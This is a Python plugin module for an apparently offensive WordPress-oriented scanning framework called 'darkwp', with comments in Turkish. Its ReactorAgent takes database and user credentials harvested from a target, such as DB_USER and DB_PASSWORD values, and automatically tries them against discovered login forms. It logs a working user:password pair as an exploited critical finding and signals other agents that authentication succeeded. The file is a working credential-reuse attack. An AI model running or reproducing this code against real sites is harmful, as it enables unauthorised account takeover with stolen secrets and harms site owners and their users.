# agents/tier20.py — AgentBus pub-sub + ReactorAgent (gec cred -> login reuse)
import sys
dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent

try:
    if not hasattr(dw.Bus, "on"):
        def _on(self, topic, fn):
            try:
                subs = getattr(self, "_subs", None)
                if subs is None:
                    subs = {}; self._subs = subs
                subs.setdefault(topic, []).append(fn)
            except Exception: pass
        dw.Bus.on = _on
    if not hasattr(dw.Bus, "emit"):
        def _emit(self, topic, data=None, src=""):
            try:
                if hasattr(self, "share"): self.share(topic, data, src=src)
                subs = getattr(self, "_subs", None) or {}
                for fn in list(subs.get(topic, [])):
                    try: fn(self, data)
                    except Exception: pass
            except Exception: pass
        dw.Bus.emit = _emit
except Exception:
    pass


class ReactorAgent(Agent):
    name = "ReactorAgent"
    def followup(self, bus, http):
        if bus.data.get("_reactor_done"): return
        bus.data["_reactor_done"] = True
        if bus.data.get("authenticated"): return
        if not bus.login_forms: return
        auth_cls = getattr(dw, "AuthAgent", None)
        if not auth_cls: return
        creds = []
        for c in (bus.data.get("creds") or []):
            raw = c.get("raw") or {}
            u = next((str(v) for k, v in raw.items() if str(k).upper() in
                      ("USER","DB_USER","USERNAME","LOGIN","DB_USERNAME","MYSQL_USER")), None)
            p = next((str(v) for k, v in raw.items() if str(k).upper() in
                      ("PASSWORD","DB_PASSWORD","DB_PASS","PASS","MYSQL_PASSWORD")), None)
            if u and p: creds.append((u, p))
        # shared creds da dene
        for sh in (bus.shared("creds") or []):
            if isinstance(sh, dict):
                u = next((str(v) for k, v in sh.items() if str(k).upper() in ("USER","DB_USER","USERNAME")), None)
                p = next((str(v) for k, v in sh.items() if str(k).upper() in ("PASSWORD","DB_PASSWORD","DB_PASS","PASS")), None)
                if u and p: creds.append((u, p))
        seen = set(); uniq = []
        for u, p in creds:
            if (u, p) in seen: continue
            seen.add((u, p)); uniq.append((u, p))
        if not uniq: return
        bus.log("\n[A71] ReactorAgent — %d cred login formlarina denenecek" % len(uniq))
        for u, p in uniq[:10]:
            if getattr(bus, "stopping", None) and bus.stopping(): break
            for lf in bus.login_forms[:3]:
                try:
                    br = http.request(lf["url"], timeout=10)
                    blen = len(br.text) if br else 0
                    if auth_cls()._try(bus, http, lf, u, p, blen):
                        bus.data["authenticated"] = True
                        bus.add_finding("Credential reuse (Reactor)", "Critical", lf["url"],
                            detail="%s:%s" % (u, p), evidence="gec bulunan cred ile giris",
                            exploited=True, confidence="kesin", how="ReactorAgent",
                            category="Auth", verification=["cred_reuse", "auth_success"])
                        try: bus.emit("auth", True, src="ReactorAgent")
                        except Exception: pass
                        return
                except Exception:
                    pass
